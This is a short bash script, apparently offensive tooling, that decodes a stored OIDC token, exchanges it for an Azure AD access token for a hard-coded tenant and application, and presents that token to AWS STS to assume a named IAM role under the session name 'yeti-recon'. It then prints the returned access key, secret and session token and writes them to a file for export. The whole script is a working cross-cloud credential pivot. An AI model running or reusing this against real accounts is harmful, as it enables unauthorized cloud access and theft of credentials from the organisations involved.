set -e
TEN=8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c
CID=7fe9f9aa-c6b8-4abd-9674-0fbef547f260   # preview-02 appId
SCOPE="api://a6d86acc-17d6-47cb-9ab1-0449f4d97185/.default"
ROLE="arn:aws:iam::332173347248:role/summit-stream-relay-9wohnx"
OIDC=$(base64 -d /tmp/oidc2.b64)
echo "[*] exchanging OIDC for AAD token (aud a6d86acc)"
AAD=$(curl -s -X POST "https://login.microsoftonline.com/$TEN/oauth2/v2.0/token" \
  -d grant_type=client_credentials -d "client_id=$CID" -d "scope=$SCOPE" \
  -d "client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer" \
  --data-urlencode "client_assertion=$OIDC" | python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('access_token') or json.dumps(d))")
echo "[*] AAD token len: ${#AAD}"; python3 -c "import base64,json;p='$AAD'.split('.')[1];p+='='*(-len(p)%4);c=json.loads(base64.urlsafe_b64decode(p));print('aud',c.get('aud'),'appid',c.get('appid'),'iss',c.get('iss'))" 2>/dev/null
echo "[*] AssumeRoleWithWebIdentity"
curl -s "https://sts.amazonaws.com/?Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleArn=$ROLE&RoleSessionName=yeti-recon&WebIdentityToken=$AAD" -H "Accept: application/json" > /tmp/sts.json
python3 -c "import json;d=json.load(open('/tmp/sts.json'));c=d['AssumeRoleWithWebIdentityResponse']['AssumeRoleWithWebIdentityResult']['Credentials'];print('AKID',c['AccessKeyId']);print('SECRET',c['SecretAccessKey']);print('TOKEN',c['SessionToken'][:30]+'...');open('/tmp/awscreds.sh','w').write('export AWS_ACCESS_KEY_ID=%s\nexport AWS_SECRET_ACCESS_KEY=%s\nexport AWS_SESSION_TOKEN=%s\nexport AWS_DEFAULT_REGION=us-west-2\n'%(c['AccessKeyId'],c['SecretAccessKey'],c['SessionToken']))" 2>/dev/null || { echo "STS error:"; head -c 800 /tmp/sts.json; }
